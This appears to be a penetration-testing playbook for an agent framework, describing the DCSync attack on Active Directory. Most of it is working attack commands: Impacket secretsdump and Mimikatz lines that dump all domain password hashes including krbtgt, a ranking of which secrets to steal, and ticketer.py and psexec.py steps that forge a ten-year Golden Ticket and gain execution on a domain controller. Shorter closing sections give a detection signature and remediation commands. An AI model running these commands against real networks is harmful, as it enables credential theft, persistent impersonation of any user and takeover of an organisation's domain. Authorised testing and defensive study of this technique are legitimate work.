---
name: "DCSync Playbook"
description: "Abuse replication rights (DS-Replication-Get-Changes + GetChangesAll) to dump krbtgt and arbitrary user NT hashes from a DC."
roe_tier: operator-go
version: "1.0.0"
---

> Ported from Decepticon v2.2.2 (BitterSecurity, Apache-2.0) and modified for Oddjob. See LICENSE-THIRD-PARTY. Commands here are run by the operator from an authorised testing host: Ghosts run only their own task kinds. Record results in Oddjob (add_finding, add_logbook_entry). Stay inside scope and the rules of engagement.

# DCSync Playbook

DCSync is not a vulnerability — it's a legitimate AD feature for
domain controllers to replicate. The "vulnerability" is when a
non-DC principal has the replication-rights ACL.

## 1. Identify DCSync candidates
In a hosted engagement, inspect the authorized collection with
`a BloodHound CE query (operator-run)` and `a BloodHound CE query (operator-run)`, or use
bounded read-only `a BloodHound CE query (operator-run)` for a specific principal.
Check data quality before treating absent edges as proof of no exposure.
Standalone OSS may use its registered `BloodHound CE ingest (operator-run)` tool instead.

Or Cypher direct:
```
MATCH (n)-[:GetChanges|GetChangesAll]->(:Domain)
RETURN DISTINCT n.name, labels(n)
```

Common holders (legitimate):
- Domain Admins, Enterprise Admins, Domain Controllers
- Exchange Trusted Subsystem (Exchange installs grant by default — historical PrivExchange)
- Replicator (rare)

Common holders (misconfig = jackpot):
- Service accounts (admins delegated mistakenly)
- Helpdesk groups
- Groups from old migrations

## 2. Execute DCSync
**Impacket** (most reliable):
```bash
# All NT hashes including krbtgt
secretsdump.py 'DOM/USER:PASS@DC_IP' -just-dc \
  -outputfile /tmp/secrets

# Just one target user
secretsdump.py 'DOM/USER:PASS@DC_IP' -just-dc-user 'krbtgt'

# With NT hash auth instead of password
secretsdump.py -hashes :NT_HASH 'DOM/USER@DC_IP' -just-dc

export KRB5CCNAME=/tmp/user.ccache
secretsdump.py -k -no-pass 'DOM/USER@DC_FQDN' -just-dc
```

**Mimikatz** (from Windows):
```
lsadump::dcsync /domain:dom.local /user:krbtgt
lsadump::dcsync /domain:dom.local /all /csv
```

## 3. Output files
secretsdump produces:
- `/tmp/secrets.ntds` — `user:RID:LM_HASH:NT_HASH:::` format
- `/tmp/secrets.ntds.kerberos` — Kerberos keys (aes256, aes128, des)
- `/tmp/secrets.ntds.cleartext` — any reversibly-encrypted passwords (rare, but yes)

## 4. Highest-value secrets to grab
| User | Why | What unlocks |
|---|---|---|
| `krbtgt` | Master Kerberos key | Golden Ticket — persistence + arbitrary user impersonation forever (until rotation) |
| `Administrator` | Built-in domain admin | Direct admin on most assets |
| Domain Admin members | Lateral movement | Most assets |
| `<trustname>$` | Trust accounts | Cross-forest movement |
| Service accounts | Often local admin on hosts | Lateral movement |
| Exchange computer accounts | Mailbox access | E-discovery / pivot |

## 5. Golden Ticket (post-DCSync)
With krbtgt NT hash:
```bash
ticketer.py -nthash KRBTGT_NT \
  -domain-sid 'S-1-5-21-XXXX-YYYY-ZZZZ' \
  -domain 'dom.local' \
  Administrator
# Produces Administrator.ccache — TGT for Administrator that lasts 10 years

export KRB5CCNAME=Administrator.ccache
psexec.py -k -no-pass 'DC@DC_FQDN'
```

## 6. Promote
```
# record this in Oddjob: add_finding or record_fact
```

## Detection signature (so you know what blue sees)
```
EventCode=4662
ObjectType=domainDNS
Properties: %{1131f6aa-9c07-11d1-f79f-00c04fc2dcd2} OR %{1131f6ad-9c07-11d1-f79f-00c04fc2dcd2}
SubjectUserName != *$  (filter out DC computer accounts)
```

## CVSS
- DCSync available to non-DC principal: `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H` = 9.0
- Already DA + DCSync: not a separate finding, just post-compromise activity

## Defender remediation
```powershell
# Audit current holders of replication rights
Get-ADObject -Identity (Get-ADDomain).DistinguishedName -Properties nTSecurityDescriptor |
  Select -ExpandProperty nTSecurityDescriptor |
  Select -ExpandProperty Access |
  Where { $_.ObjectType -in @('1131f6aa-9c07-11d1-f79f-00c04fc2dcd2','1131f6ad-9c07-11d1-f79f-00c04fc2dcd2') } |
  Format-Table IdentityReference, ActiveDirectoryRights

# Remove unauthorized holders via dsacls
dsacls "DC=dom,DC=local" /R "DOM\BadPrincipal"
```
